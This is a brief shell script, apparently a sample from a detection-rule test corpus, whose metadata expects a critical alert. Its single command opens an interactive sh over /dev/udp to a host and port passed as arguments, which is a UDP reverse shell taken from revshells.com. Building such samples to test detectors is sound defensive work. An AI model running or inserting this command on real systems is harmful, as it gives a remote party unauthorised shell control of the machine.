#!/bin/sh
# @file bash-dev-udp.sh
# @brief An interactive sh on a UDP socket.
# @author Santiago Caicedo
#
# source: revshells.com, Bash udp
# mode: reverse-udp
# needs: bash
# expect: alert
# rule: R1
# severity: critical

exec bash -c "sh -i >& /dev/udp/$1/$2 0>&1"
